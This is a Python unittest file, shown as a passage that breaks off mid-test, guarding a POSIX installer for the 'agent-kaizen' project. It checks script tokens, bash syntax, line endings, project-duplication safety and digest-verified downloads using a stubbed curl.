"""Static guards on the Linux/macOS installer (installer-common.sh, install-agent-kaizen.sh, setup.sh).

These lock in the core-robustness parity brought over from the Windows installer so it cannot
silently regress:
  * Turso build deps -- the bootstrap installs a C toolchain (build-essential/gcc + curl), and the
    repo-local setup ensures Rust (rustup, DEVROOT-scoped) before compiling pyturso, wheels-first,
    with an `import turso` acceptance check.
  * PATH/env persistence (ak_add_path_entry / ak_persist_env), a distinct SKIPPED status, a download
    cache, sysexits-style exit codes, DEVROOT validation, and non-interactive apt.
On a POSIX host with native bash the scripts are also parsed (`bash -n`) so an edit that breaks
syntax fails the suite rather than a user's install.
"""

from __future__ import annotations

import platform
import hashlib
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

from installer_posix_bundle import assembled_source, part_paths
from tests._fixture_isolation import inherited_test_root, temp_test_root

SETUP = Path(__file__).resolve().parents[1] / "setup"
WORK_ROOT = inherited_test_root()
COMMON = SETUP / "installer-common.sh"
COMMON_PARTS = tuple(
    sorted((SETUP / "installer-common-posix").glob("*.sh"))
)
BOOT = SETUP / "install-agent-kaizen.sh"
LOCAL = SETUP / "setup.sh"
REQUIREMENTS = SETUP.parent / "requirements-kaizen.txt"
HARNESS = Path(__file__).resolve().parent / "wsl-sandbox-test.ps1"


def _usable_bash() -> str | None:
    """Resolve a bash that can actually run a POSIX script, or None.

    A bare ``"bash"`` handed to :mod:`subprocess` is resolved by ``CreateProcess``, which searches
    ``System32`` before ``PATH``; on Windows that reaches the WSL launcher rather than a shell, and
    a machine with no installed distribution fails with a message that looks like a test failure.
    Prefer an installed Git Bash, never ``System32``, and prove the candidate runs before using it.
    """
    candidates = [shutil.which("bash")]
    if platform.system() == "Windows":
        for base in (os.environ.get("ProgramW6432"), os.environ.get("ProgramFiles")):
            if base:
                candidates += [str(Path(base) / "Git" / part / "bash.exe") for part in ("bin", "usr/bin")]
    for candidate in dict.fromkeys(c for c in candidates if c and Path(c).is_file()):
        if Path(candidate).parent.name.lower() == "system32":
            continue
        try:
            probe = subprocess.run([candidate, "-c", "printf ok"], capture_output=True, text=True, timeout=60)
        except OSError:
            continue
        if probe.returncode == 0 and probe.stdout.strip() == "ok":
            return candidate
    return None


BASH = _usable_bash()


class InstallerShStaticTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.common = "\n".join(
            path.read_text(encoding="utf-8")
            for path in (COMMON, *COMMON_PARTS)
        )
        cls.boot = assembled_source()
        cls.local = LOCAL.read_text(encoding="utf-8")
        cls.requirements = REQUIREMENTS.read_text(encoding="utf-8")

    def _assert_all(self, text: str, tokens, where: str):
        for tok in tokens:
            self.assertIn(tok, text, f"expected token missing in {where}: {tok}")

    def test_common_library_tokens(self):
        self._assert_all(self.common, (
            "ak_step_skipped",        # distinct SKIPPED status
            "SKIPPED",
            "ak_add_path_entry",      # PATH persistence (mirror Add-AkPathEntry)
            "ak_persist_env",         # env persistence (CARGO_HOME/RUSTUP_HOME)
            "ak_ensure_rust",         # rustup into DEVROOT-scoped CARGO_HOME/RUSTUP_HOME
            "ak_failure_report",      # failure report (mirror Write-AkFailureReport)
            "NO_COLOR",               # TTY/NO_COLOR-aware color (cli-design)
            "AK_EX_UNAVAILABLE",      # sysexits-style exit codes
            "already downloaded",     # download cache-skip (Verify pillar)
            "ak_sha256_file",         # portable SHA-256 (sha256sum / shasum / openssl)
            "ak_verify_shape",        # package magic + size floor (mirror Test-AkDownloadedFile)
            "ak_reject_download",     # quarantine a failed artifact (mirror Move-AkRejectedDownload)
            "ak_record_download",     # declare the digest of the bytes this installer promoted
            "ak_recorded_digest",     # hold a cached artifact to that declaration (the ARC-057 standard)
            "--sha256",               # per-artifact expected digest
            ".partial-",              # unique same-directory partial, promoted only after verifying
            "ak_install_skills",      # shared skills installer (normal install parity with Windows)
            "api.github.com/users/LevyBytes",  # live skill-repo enumeration (mirror Ensure-Skills)
        ), "installer-common.sh")

    def test_download_verification_is_structurally_enforced(self):
        # The transfer must land on the partial, never on the destination, and the destination may
        # only ever be reached by the atomic promotion after verification.
        body = self.common[self.common.index("ak_download() {"):]
        body = body[:body.index("\nak_resolve_python() {")]
        self.assertIn('-o "$partial"', body)
        self.assertIn('wget -O "$partial"', body)
        self.assertNotIn('-o "$out"', body)
        self.assertNotIn('wget -O "$out"', body)
        self.assertLess(body.index("ak_sha256_file"), body.index('mv -f "$partial" "$out"'))
        # A cache entry is only ever accepted against a digest -- the caller's pin, or the digest this
        # installer recorded when it promoted those bytes. Shape and size alone never accept one.
        self.assertLess(body.index("ak_recorded_digest"), body.index("already downloaded"))
        # Every call site declares a verification basis, and the rustup script -- the one artifact
        # the installer executes -- is only executed when its download verified.
        self.assertIn('ak_download --sha256 "$AK_PYTURSO_WHEEL_SHA256"', self.local)
        rust = self.common[self.common.index("ak_ensure_rust() {"):]
        rust = rust[:rust.index("\nak_install_skills() {")]
        self.assertIn("--shape shell", rust)
        self.assertIn('"$init" || return 1', rust)
        self.assertLess(rust.index("ak_download"), rust.index('sh "$init"'))

    def test_bootstrap_tokens(self):
        self._assert_all(self.boot, (
            "have_cc",                # C-compiler detection
            "ensure_build_toolchain",
            "install_build_pkgs",
            "build-essential",        # apt C toolchain for the pyturso build
            "DEBIAN_FRONTEND=noninteractive",  # no tzdata hang on bare Ubuntu
            "validate_devroot",       # reject protected roots (no silent fallback)
            "select_dev_tools",       # interactive optional-dependency menu
            "ensure_ca_certs",        # HTTPS CA bundle for pip even without the toolchain
            "install_optional_tools", # apt-install selected Node/CMake/.NET
            "--with-rust",            # opt into the Rust + C toolchain (else Turso uses its wheel)
            "--with-claude-runtime",  # approved opt-in Claude subscription runtime selector
            "AK_WITH_CLAUDE_RUNTIME", # approved environment selector
            "--project-name",         # rename: clone folder + workspace name
            "--duplicate",            # in-installer duplication of an existing agent-kaizen
            "--new-venv",             # duplicate with a separate venv instead of sharing kaizen
            "detect_source_project",  # find a git-backed agent-kaizen to duplicate from
            "direct_child_paths",     # include dot-prefixed direct-child source/collision authority
            "maybe_offer_duplication",# interactive offer when an existing project is detected
            "read_project_name",      # fresh-install rename prompt (parity with Windows)
            "Choose [1/2/3]",         # 3-option duplication menu (same venv / separate venv / skip)
            "AK_NAME_EXPLICIT",       # only prompt for a fresh-install name when not set by flag/env
            "step_dup_create",        # duplication: link engine + copy customizable files
            "KAIZEN_REPO_ROOT",       # kaizen.sh wrapper isolates the new project's DB
            "AK_PROJECT_NAME",        # rename threaded from the bootstrap to the setup engine
            "--extension-mode",       # link/copy ownership choice
            "AK_EXTENSION_MODE_EXPLICIT", # do not reprompt an explicit environment/CLI link choice
            "--extension-id",         # unique copied VS Code identity
            "step_dup_extension",     # native link/copy extension ownership + master write
            'ln -s "$src" "$ext"',    # link mode symlinks the shared master extension tree
            "classify_dup_project",    # ABSENT/MANAGED/FOREIGN project ownership
            "resolve_duplication_plan",# extension ownership + transition state machine
            "DENY_COPY_TO_LINK",       # preserve project-owned copied customization
            "CONVERT_LINK_TO_COPY",    # supported reversible link-to-copy transition
            "commit_extension_stage", # exclusive same-parent rename, never mv nesting
            "quarantine_extension_link", # move first, then verify the quarantined binding
            "confirm_duplication_plan", # show and explicitly confirm the resolved topology before mutation
            'hasattr(libc, "renameat2")', # Linux atomic no-replace rename
            'hasattr(libc, "renamex_np")', # macOS atomic exclusive rename
            "managed-project rerun",   # warm path preserves customization
            "write_master_config",    # native flat master descriptor writer
            "kaizen-extension.json",  # exact descriptor filename the extension reads
            '"version": 1,',          # version is the JSON NUMBER 1 (not a string)
            '"masterProject": "$DEVROOT/%s"',  # single-quoted printf keeps $DEVROOT literal
        ), "install-agent-kaizen.sh")
        # The project_mode.py helper and its plan/apply ceremony are fully retired from the .sh installers.
        self.assertNotIn("project_mode", self.boot)
        # The literal $DEVROOT token must reach the file unexpanded via a single-quoted printf format.
        self.assertIn(
            r"""printf '{"version": 1, "masterProject": "$DEVROOT/%s"}\n'""",
            self.boot,
        )
        # The extension link/copy is written before the master descriptor in the duplication step.
        dup_start = self.boot.index("step_dup_extension() {")
        dup_end = self.boot.index("step_dup_wrapper() {")
        dup_body = self.boot[dup_start:dup_end]
        self.assertLess(dup_body.index('ln -s "$src" "$ext"'), dup_body.index("write_master_config"))
        self.assertNotIn('rm -- "$ext"', dup_body)
        self.assertNotIn("remove_extension_link_quarantine", self.boot)
        self.assertIn("retained inactive exact master link", dup_body)
        self.assertIn("find \"$DEVROOT\" -mindepth 1 -maxdepth 1", self.boot)
        main = self.boot[self.boot.index("if [ -n \"$AK_DUPLICATE\" ]; then\n  confirm_duplication_plan"):]
        self.assertLess(main.index("confirm_duplication_plan"), main.index("run_step create"))

    def test_setup_tokens(self):
        self._assert_all(self.local, (
            "step_rust",              # Rust step before deps
            "ak_ensure_rust",
            "import turso",           # pre-flight skip + acceptance smoke check (pyturso imports as turso)
            "ak_have_pyturso_wheel",
            "--prefer-binary",        # wheels-first pip when the toolchain is selected
            "--only-binary=:all:",    # wheel-only when no toolchain (clean error if no wheel)
            "--find-links",
            'version("pyturso")',     # derive the installed version used for wheel caching
            '"pyturso==$pyturso_version"', # cache exactly the installed build for reuse
            "--pyturso-wheel-sha256", # required companion pin for the operator-supplied wheel URL
            "AK_PYTURSO_WHEEL_SHA256",# same pin from the environment (parity with -PyTursoWheelSha256)
            "AK_TOOL_RUST",           # toolchain choice threaded from the bootstrap menu
            "AK_WITH_CLAUDE_RUNTIME", # direct setup supports the approved environment selector
            "step_claude_runtime",    # warm-check/install/recheck runtime step
            "$REPO_ROOT/setup/claude_runtime_setup.py", # one audited runtime setup helper
            "/node/bin/node",         # exact DEVROOT-managed Node; never a PATH/system fallback
            "/node/bin/npm",          # exact DEVROOT-managed npm
            "AK_PROJECT_NAME",        # rename: project name from the bootstrap
            "WS_LABEL",               # parameterized workspace display label
            "ak_install_skills",      # normal install now selects + installs skills (not scaffold-only)
            "-vscode.sh",             # normal install writes its own VS Code launcher (parity)
            "configure_master_project", # native flat configured-master write after workspace setup
            "kaizen-extension.json",  # exact descriptor filename the extension reads
            '"version": 1,',          # version is the JSON NUMBER 1 (not a string)
            '"masterProject": "$DEVROOT/%s"',  # single-quoted printf keeps $DEVROOT literal
        ), "setup.sh")
        self.assertNotIn("project_mode", self.local)  # helper + plan/apply ceremony retired from setup.sh
        self.assertIn("pyturso==0.6.1", self.requirements)  # retain the dependency-pin guard

    def test_claude_runtime_selector_contract(self):
        self._assert_all(self.boot, (
            'AK_WITH_CLAUDE_RUNTIME="${AK_WITH_CLAUDE_RUNTIME:-0}"',
            '--with-claude-runtime) AK_WITH_CLAUDE_RUNTIME=1',
            '1|true|enabled',
            '0|false|disabled|""',
            'args+=("--with-claude-runtime")',
            '"selection": {"claudeRuntime": %s}',
        ), "install-agent-kaizen.sh")
        self._assert_all(self.local, (
            'AK_WITH_CLAUDE_RUNTIME="${AK_WITH_CLAUDE_RUNTIME:-0}"',
            '--with-claude-runtime) AK_WITH_CLAUDE_RUNTIME=1',
            'ak_step_obj claude-runtime',
            "ak_assert_network_allowed 'Claude Agent SDK runtime installation'",
            '"$VENV_PY" "$helper" install',
        ), "setup.sh")

        # CLI parsing happens before normalization, so the approved flag overrides an environment
        # value of false/disabled. The provider selection is not reset by --no-dev-tools.
        self.assertLess(
            self.boot.index('--with-claude-runtime) AK_WITH_CLAUDE_RUNTIME=1'),
            self.boot.index('AK_WITH_CLAUDE_RUNTIME="$(normalize_bool'),
        )
        no_dev_start = self.boot.index('if [ "$AK_NO_DEV_TOOLS" -eq 1 ]')
        no_dev_end = self.boot.index('\n  fi', no_dev_start) + len('\n  fi')
        no_dev_block = self.boot[no_dev_start:no_dev_end]
        self.assertTrue(no_dev_block.strip())
        self.assertNotIn('AK_WITH_CLAUDE_RUNTIME=', no_dev_block)

        deps_step = self.local.index("ak_run_step deps '")
        runtime_step = self.local.index("ak_run_step claude-runtime '")
        skills_step = self.local.index("ak_run_step skills '")
        self.assertLess(deps_step, runtime_step)
        self.assertLess(runtime_step, skills_step)
        runtime_body = self.local[
            self.local.index('step_claude_runtime() {'):
            self.local.index('step_skills() {')
        ]
        self.assertNotIn('command -v node', runtime_body)
        self.assertNotIn('command -v npm', runtime_body)
        self.assertLess(runtime_body.index('"$VENV_PY" "$helper" check'), runtime_body.index('ak_assert_network_allowed'))
        self.assertLess(runtime_body.index('ak_assert_network_allowed'), runtime_body.index('"$VENV_PY" "$helper" install'))

    @unittest.skipUnless(platform.system() != "Windows" and shutil.which("bash"), "native bash not available")
    def test_claude_runtime_cli_overrides_environment_in_plan(self):
        WORK_ROOT.mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(prefix="ak-posix-selector-", dir=WORK_ROOT) as temporary:
            root = Path(temporary)
            plan = root / "plan.json"
            environment = dict(os.environ)
            environment["AK_WITH_CLAUDE_RUNTIME"] = "disabled"
            proc = subprocess.run(
                [
                    "bash", str(BOOT), "--devroot", str(root / "dev"), "--plan-only",
                    "--no-input", "--no-dev-tools", "--with-claude-runtime",
                    "--emit-plan-json", str(plan),
                ],
                capture_output=True,
                env=environment,
                text=True,
                timeout=120,
            )
            self.assertEqual(proc.returncode, 0, proc.stderr)
            self.assertTrue(json.loads(plan.read_text(encoding="utf-8"))["selection"]["claudeRuntime"])

            environment["AK_WITH_CLAUDE_RUNTIME"] = "maybe"
            invalid = subprocess.run(
                ["bash", str(BOOT), "--devroot", str(root / "dev"), "--plan-only", "--no-input"],
                capture_output=True,
                env=environment,
                text=True,
                timeout=120,
            )
            self.assertEqual(invalid.returncode, 64)
            self.assertIn("invalid AK_WITH_CLAUDE_RUNTIME boolean", invalid.stderr)

    @unittest.skipUnless(platform.system() != "Windows" and shutil.which("bash"), "native bash not available")
    def test_duplicate_state_machine_is_dry_run_safe_warm_idempotent_and_collision_closed(self):
        WORK_ROOT.mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(prefix="ak-posix-duplicate-", dir=WORK_ROOT) as temporary:
            root = Path(temporary)
            devroot = root / "dev"
            source = devroot / ".master"
            (source / ".git").mkdir(parents=True)
            (source / "kaizen_components").mkdir()
            (source / "extension").mkdir()
            (source / "kaizen.py").write_text("# shared engine\n", encoding="utf-8")
            (source / "extension" / "package.json").write_text(json.dumps({"publisher": "agent-kaizen", "name": "controller", "displayName": "Kaizen Controller", "version": "1.0.0"}, indent=2) + "\n", encoding="utf-8")
            venv_bin = devroot / "Python" / "venvs" / "kaizen" / "bin"
            venv_bin.mkdir(parents=True)
            os.symlink(sys.executable, venv_bin / "python")

            def managed_target(name: str, extension_link: bool = False) -> Path:
                target = devroot / name
                target.mkdir()
                os.symlink(source / "kaizen.py", target / "kaizen.py")
                os.symlink(source / "kaizen_components", target / "kaizen_components")
                if extension_link:
                    os.symlink(source / "extension", target / "extension")
                return target

            target = managed_target("warm-target", extension_link=True)
            sentinels = [target / "AGENTS.md", target / "setup" / "custom.txt", target / "kaizen.sh", target / "_workspace" / "custom.code-workspace", target / "AI" / "db" / "kaizen.db", target / ".agents" / "skills" / "custom.txt"]
            for index, sentinel in enumerate(sentinels):
                sentinel.parent.mkdir(parents=True, exist_ok=True)
                sentinel.write_text(f"sentinel-{index}\n", encoding="utf-8")
            before = {str(path): hashlib.sha256(path.read_bytes()).hexdigest() for path in sentinels}
            marker = "# Resolve project mode and the read-only duplicate state before any plan output or setup step."
            prefix = assembled_source().split(marker, 1)[0]
            harness = root / "duplicate-harness.sh"
            harness.write_text(prefix + r'''
AK_SOURCE_PROJECT="$DEVROOT/.master"
DUP_VENV="$DEVROOT/Python/venvs/kaizen"
set_dup_steps
resolve_duplication_plan
assert_duplication_plan_allowed
step_dup_create
step_dup_venv
step_dup_extension
step_dup_wrapper
step_dup_db
step_dup_skills
step_dup_workspace
printf 'RESULT:%s:%s:%s\n' "$AK_PROJECT_STATE" "$AK_EXTENSION_STATE" "$AK_DUP_ACTION"
''', encoding="utf-8")

            def run_harness(*extra: str) -> subprocess.CompletedProcess[str]:
                return subprocess.run(["bash", str(harness), "--devroot", str(devroot), "--duplicate", "warm-target", "--no-input", *extra], capture_output=True, text=True, timeout=120)

            warm = run_harness("--extension-mode", "link")
            self.assertEqual(warm.returncode, 0, warm.stderr)
            after = {str(path): hashlib.sha256(path.read_bytes()).hexdigest() for path in sentinels}
            self.assertEqual(after, before)
            self.assertIn("RESULT:MANAGED:LINK_CURRENT:NOOP_LINK", warm.stdout)

            converted = run_harness("--extension-mode", "copy", "--extension-id", "copy.warm", "--extension-display-name", "Warm Café")
            self.assertEqual(converted.returncode, 0, converted.stderr)
            self.assertFalse((target / "extension").is_symlink())
            copied_package = json.loads((target / "extension" / "package.json").read_text(encoding="utf-8"))
            self.assertEqual((copied_package["publisher"], copied_package["name"], copied_package["displayName"]), ("copy", "warm", "Warm Café"))
            self.assertEqual({str(path): hashlib.sha256(path.read_bytes()).hexdigest() for path in sentinels}, before)
            recovery_links = list(target.glob(".extension.ak-link-*"))
            self.assertEqual(len(recovery_links), 1)
            self.assertTrue(recovery_links[0].is_symlink())
            self.assertEqual(recovery_links[0].resolve(), (source / "extension").resolve())

            unicode_warm = run_harness("--extension-mode", "copy", "--extension-id", "copy.warm", "--extension-display-name", "Warm Café")
            self.assertEqual(unicode_warm.returncode, 0, unicode_warm.stderr)
            self.assertIn("RESULT:MANAGED:COPY_OWNED:NOOP_COPY", unicode_warm.stdout)
            self.assertEqual(list(target.glob(".extension.ak-link-*")), recovery_links)

            copy_to_link = subprocess.run(["bash", str(BOOT), "--devroot", str(devroot), "--duplicate", "warm-target", "--extension-mode", "link", "--plan-only", "--no-input"], capture_output=True, text=True, timeout=120)
            self.assertEqual(copy_to_link.returncode, 0, copy_to_link.stderr)
            self.assertIn("DENY_COPY_TO_LINK", copy_to_link.stdout)

            absent_snapshot = {str(path.relative_to(devroot)): (path.lstat().st_mtime_ns, os.readlink(path) if path.is_symlink() else hashlib.sha256(path.read_bytes()).hexdigest() if path.is_file() else "dir") for path in devroot.rglob("*")}
            dry_run = subprocess.run(["bash", str(BOOT), "--devroot", str(devroot), "--duplicate", "absent-target", "--plan-only", "--no-input"], capture_output=True, text=True, timeout=120)
            self.assertEqual(dry_run.returncode, 0, dry_run.stderr)
            self.assertIn("CREATE_LINK", dry_run.stdout)
            self.assertEqual({str(path.relative_to(devroot)): (path.lstat().st_mtime_ns, os.readlink(path) if path.is_symlink() else hashlib.sha256(path.read_bytes()).hexdigest() if path.is_file() else "dir") for path in devroot.rglob("*")}, absent_snapshot)

            collision_target = managed_target("collision-target")
            peer = devroot / ".peer" / "extension"
            peer.mkdir(parents=True)
            peer_manifest = peer / "package.json"
            peer_manifest.write_text(json.dumps({"publisher": "copy", "name": "collision", "displayName": "Different Display", "version": "1.0.0"}, indent=2) + "\n", encoding="utf-8")
            collision_args = ["bash", str(BOOT), "--devroot", str(devroot), "--duplicate", collision_target.name, "--extension-mode", "copy", "--extension-id", "copy.collision", "--extension-display-name", "Copy Collision", "--plan-only", "--no-input"]
            id_collision = subprocess.run(collision_args, capture_output=True, text=True, timeout=120)
            self.assertIn("Copied extension ID collides", id_collision.stdout)
            peer_manifest.write_text(json.dumps({"publisher": "other", "name": "identity", "displayName": "copy collision", "version": "1.0.0"}, indent=2) + "\n", encoding="utf-8")
            display_collision = subprocess.run(collision_args, capture_output=True, text=True, timeout=120)
            self.assertIn("Copied extension display name collides", display_collision.stdout)

            outside = root / "outside"
            outside.mkdir()
            (outside / "sentinel.txt").write_text("outside\n", encoding="utf-8")
            os.symlink(outside, devroot / "rootlink-target")
            reparse = subprocess.run(["bash", str(BOOT), "--devroot", str(devroot), "--duplicate", "rootlink-target", "--plan-only", "--no-input"], capture_output=True, text=True, timeout=120)
            self.assertIn("DENY_PROJECT_FOREIGN", reparse.stdout)
            self.assertEqual((outside / "sentinel.txt").read_text(encoding="utf-8"), "outside\n")

            confirmation_snapshot = {str(path.relative_to(devroot)): (path.lstat().st_mtime_ns, os.readlink(path) if path.is_symlink() else hashlib.sha256(path.read_bytes()).hexdigest() if path.is_file() else "dir") for path in devroot.rglob("*")}
            unconfirmed = subprocess.run(["bash", str(BOOT), "--devroot", str(devroot), "--duplicate", "confirmation-target", "--extension-mode", "link", "--no-input"], capture_output=True, text=True, timeout=120)
            self.assertEqual(unconfirmed.returncode, 64, unconfirmed.stderr)
            self.assertIn("requires interactive confirmation or explicit --assume-yes", unconfirmed.stderr)
            self.assertFalse((devroot / "confirmation-target").exists())
            self.assertEqual({str(path.relative_to(devroot)): (path.lstat().st_mtime_ns, os.readlink(path) if path.is_symlink() else hashlib.sha256(path.read_bytes()).hexdigest() if path.is_file() else "dir") for path in devroot.rglob("*")}, confirmation_snapshot)

            confirmation_harness = root / "confirmation-harness.sh"
            confirmation_harness.write_text(prefix + r'''
AK_SOURCE_PROJECT="$DEVROOT/.master"
set_dup_steps
resolve_duplication_plan
confirm_duplication_plan
printf 'CONFIRMED\n'
''', encoding="utf-8")
            confirmed = subprocess.run(["bash", str(confirmation_harness), "--devroot", str(devroot), "--duplicate", "confirmation-target", "--extension-mode", "link", "--no-input", "--assume-yes"], capture_output=True, text=True, timeout=120)
            self.assertEqual(confirmed.returncode, 0, confirmed.stderr)
            self.assertIn("CONFIRMED", confirmed.stdout)

            quarantine_target = managed_target("quarantine-target", extension_link=True)
            quarantine_harness = root / "quarantine-harness.sh"
            quarantine_harness.write_text(prefix + r'''
AK_SOURCE_PROJECT="$DEVROOT/.master"
DUP_VENV="$DEVROOT/Python/venvs/kaizen"
target="$DEVROOT/quarantine-target"
link="$target/extension"
expected="$AK_SOURCE_PROJECT/extension"
quarantine_extension_link "$DUP_VENV/bin/python" "$link" "$expected" "$target"
quarantine="$AK_EXTENSION_QUARANTINE"
mkdir "$link"
printf 'racer\n' > "$link/racer.txt"
if restore_extension_link_quarantine "$DUP_VENV/bin/python" "$quarantine" "$link" "$expected"; then exit 91; fi
printf 'QUARANTINE:%s:%s\n' "$quarantine" "$AK_EXTENSION_QUARANTINE_ERROR"
''', encoding="utf-8")
            quarantined = subprocess.run(["bash", str(quarantine_harness), "--devroot", str(devroot), "--no-input"], capture_output=True, text=True, timeout=120)
            self.assertEqual(quarantined.returncode, 0, quarantined.stderr)
            self.assertIn("RECOVERY REQUIRED: extension destination is occupied", quarantined.stdout)
            self.assertEqual((quarantine_target / "extension" / "racer.txt").read_text(encoding="utf-8"), "racer\n")
            quarantines = list(quarantine_target.glob(".extension.ak-link-*"))
            self.assertEqual(len(quarantines), 1)
            self.assertEqual(quarantines[0].resolve(), (source / "extension").resolve())

    # The WSL harness is a Windows-only maintainer tool that may not be part of every checkout; only
    # validate its contract when it is present rather than forcing it into the shipped tree.
    @unittest.skipUnless(HARNESS.is_file(), "WSL sandbox harness not in this checkout (maintainer tool)")
    def test_harness_present(self):
        text = HARNESS.read_text(encoding="utf-8")
        # Isolation contract: local source is staged + cloned; the run is a throwaway instance.
        self.assertIn("--repo-source", text)
        self.assertIn("wsl.exe", text)
        self.assertEqual(text.lower().count("#requires -version 5.1"), 1)
        self.assertIn("KAIZEN_TEST_RUN_ID", text)
        self.assertIn("KAIZEN_TEST_TEMP_ROOT", text)
        self.assertIn("Assert-RunId", text)
        self.assertIn("$OuterTestRun", text)
        self.assertIn("STATUS=NOT_RUN DISPOSITION=retained WSL ownership", text)
        self.assertIn("} finally {", text)
        self.assertNotIn("AI\\work\\wsl", text)
        self.assertNotRegex(text, r"Remove-Item[^\n]+ErrorAction\s+SilentlyContinue")

    def test_shipped_posix_scripts_carry_no_carriage_returns(self):
        """A CR in a shipped POSIX script makes bash abort at runtime with ``$'\\r': command not
        found`` (exit 127), which is how three of these scripts broke the WSL installer lane.

        Checked against the WORKING TREE, not the index, and deliberately not gated on platform.
        ``.gitattributes`` declares ``* text=auto eol=lf``, so a correct checkout materializes these
        scripts with LF on every host including Windows; this therefore fires on a contaminated
        checkout rather than on every Windows clone. The index is normalized to LF on commit anyway,
        so an index-only check would be near-tautological -- and would pass over exactly the tree
        that fails a POSIX run, which is the fault actually being guarded against.

        ``bash -n`` cannot stand in for this, because what it catches depends on the script's SHAPE.
        A CR inside a compound command breaks the parse: on Ubuntu bash 5.2 the ``for ...; do`` at
        ``installer-common.sh:37`` fails with ``syntax error near unexpected token $'do\\r'`` and
        exit 2, by path and on stdin alike. A purely line-oriented script parses clean and exits 0,
        and its CRs surface only when it runs -- a blank line becomes the command ``$'\\r'``
        (``command not found``, exit 127) and every other line carries its CR into its last word. So
        ``bash -n`` answers for some shipped scripts and not for others; a byte-level check is the
        only one that answers for all of them.
        """
        contaminated = {}
        for p in (COMMON, *COMMON_PARTS, BOOT, *part_paths(), LOCAL):
            carriage_returns = p.read_bytes().count(b"\r")
            if carriage_returns:
                contaminated[p.relative_to(SETUP.parent).as_posix()] = carriage_returns
        self.assertEqual(
            contaminated, {},
            "CRLF in a shipped POSIX script; restore LF line endings in the working tree",
        )

    # Only run on a POSIX host: on Windows CI `bash` resolves to Git Bash / the WSL launcher whose
    # stdin handling is unreliable, giving false failures. The selected Ubuntu development job uses
    # native bash, which
    # is the meaningful platform for a Linux installer's syntax check. (shellcheck is intentionally
    # not gated here -- at warning level it flags intentional patterns like unquoted $SUDO, and at
    # error level it only duplicates this parse check.)
    #
    # The bytes are fed exactly as shipped. An earlier revision stripped `\r\n` to `\n` first, which
    # normalized away the one corruption a shipped-script check most needs to see; line endings are
    # proven by `test_shipped_posix_scripts_carry_no_carriage_returns` above, which runs everywhere.
    @unittest.skipUnless(platform.system() != "Windows" and shutil.which("bash"), "native bash not available")
    def test_bash_syntax(self):
        for p in (COMMON, *COMMON_PARTS, BOOT, *part_paths(), LOCAL):
            proc = subprocess.run(["bash", "-n"], input=p.read_bytes(), capture_output=True, timeout=30)
            self.assertEqual(proc.returncode, 0, f"{p.name}:\n{proc.stderr.decode(errors='replace')}")


# `ak_download` is a supply-chain boundary: the artifacts it fetches are a Python wheel containing
# native code and a shell script that is executed. Static token checks cannot prove that a bad
# artifact is refused, so these fixtures drive the real function under bash with a stubbed transfer.
#
# The gate is a proven bash, deliberately without the `platform.system() != "Windows"` clause the
# stdin-based checks above carry: those feed scripts on stdin, which is the unreliable part under
# Git Bash, while these invoke a staged script by path. Skipping here would leave the digest
# contract unproven on the only host that runs the suite by default.
@unittest.skipUnless(BASH, "no usable bash (Git Bash or POSIX) on this host")
class DownloadVerificationTest(unittest.TestCase):
    """Runtime proof that ak_download verifies before it promotes and refuses a bad cache entry."""

    BODY = b"pyturso wheel payload that is long enough to clear the size floor\n"
    # The rustup script is the one artifact the installer executes, so its fixtures need shell shape.
    SHELL_BODY = b"#!/bin/sh\n# rustup-init stand-in, long enough to clear the size floor\nexit 0\n"
    RUSTUP_URI = "https://sh.rustup.rs"

    @classmethod
    def setUpClass(cls):
        cls.digest = hashlib.sha256(cls.BODY).hexdigest()

    @staticmethod
    def _stage(root: Path) -> Path:
        # The working tree may hold CRLF copies of the installer sources (`git ls-files --eol`
        # reports `i/lf w/crlf` on a Windows checkout), which bash cannot source. Stage LF copies.
        staged = root / "setup"
        for source in (COMMON, LOCAL, *COMMON_PARTS):
            target = staged / source.relative_to(SETUP)
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_bytes(source.read_bytes().replace(b"\r\n", b"\n"))
        return staged

    def _download(self, root: Path, *args: str, body: bytes | None = None, exit_code: int = 0):
        """Run ak_download against a stubbed transfer and return the completed process.

        The stub is a shell function, so `command -v curl` finds it exactly as the real binary
        would be found and no PATH is mutated.
        """
        staged = self._stage(root)
        calls = root / "curl-calls"
        calls.unlink(missing_ok=True)  # count transfers made by THIS invocation, not the whole test
        payload = root / "payload.bin"
        payload.write_bytes(self.BODY if body is None else body)
        harness = root / "harness.sh"
        harness.write_bytes(
            (
                "#!/usr/bin/env bash\n"
                "set -Eeuo pipefail\n"
                f'source "{staged.as_posix()}/installer-common.sh"\n'
                f'AK_LOG_ROOT="{(root / "logs").as_posix()}"\n'
                "curl() {\n"
                '  local out="" previous=""\n'
                '  for argument in "$@"; do\n'
                '    [ "$previous" = "-o" ] && out="$argument"\n'
                '    previous="$argument"\n'
                "  done\n"
                f'  printf "call\\n" >> "{calls.as_posix()}"\n'
                f'  cat "{payload.as_posix()}" > "$out"\n'
                f"  return {exit_code}\n"
                "}\n"
                'ak_download "$@"\n'
            ).encode("utf-8")
        )
        proc = subprocess.run(
            [BASH, harness.as_posix(), *args],
            capture_output=True,
            text=True,
            timeout=120,
            env={**os.environ, "AK_NO_PROGRESS": "1"},
        )
        proc.calls = calls.read_text(encoding="utf-8").count("call") if calls.exists() else 0
        return proc

    @staticmethod
    def _residue(out: Path) -> tuple[list[Path], list[Path]]:
        parent = out.parent
        return sorted(parent.glob(f"{out.name}.partial*")), sorted(parent.glob(f"{out.name}.rejected*"))

    def test_download_promotes_only_after_the_digest_verifies(self):
        with temp_test_root("ak-download-ok-") as root:
            out = root / "cache" / "pyturso-0.6.1.whl"
            args = ("--sha256", self.digest, "--min-bytes", "16", "https://example.invalid/w.whl", out.as_posix())
            first = self._download(root, *args)
            self.assertEqual(first.returncode, 0, first.stderr)
            self.assertEqual(out.read_bytes(), self.BODY)
            self.assertEqual(self._residue(out), ([], []))
            self.assertEqual(first.calls, 1)
            # A warm re-run re-verifies the cache instead of refetching it.
            second = self._download(root, *args)
            self.assertEqual(second.returncode, 0, second.stderr)
            self.assertEqual(second.calls, 0)
            self.assertIn("already downloaded", second.stdout)

    def test_correctly_sized_but_wrong_content_cache_entry_is_refused(self):
        with temp_test_root("ak-download-cache-") as root:
            out = root / "cache" / "pyturso-0.6.1.whl"
            out.parent.mkdir(parents=True)
            # Same length as the expected artifact, different bytes: the size-only check accepted this.
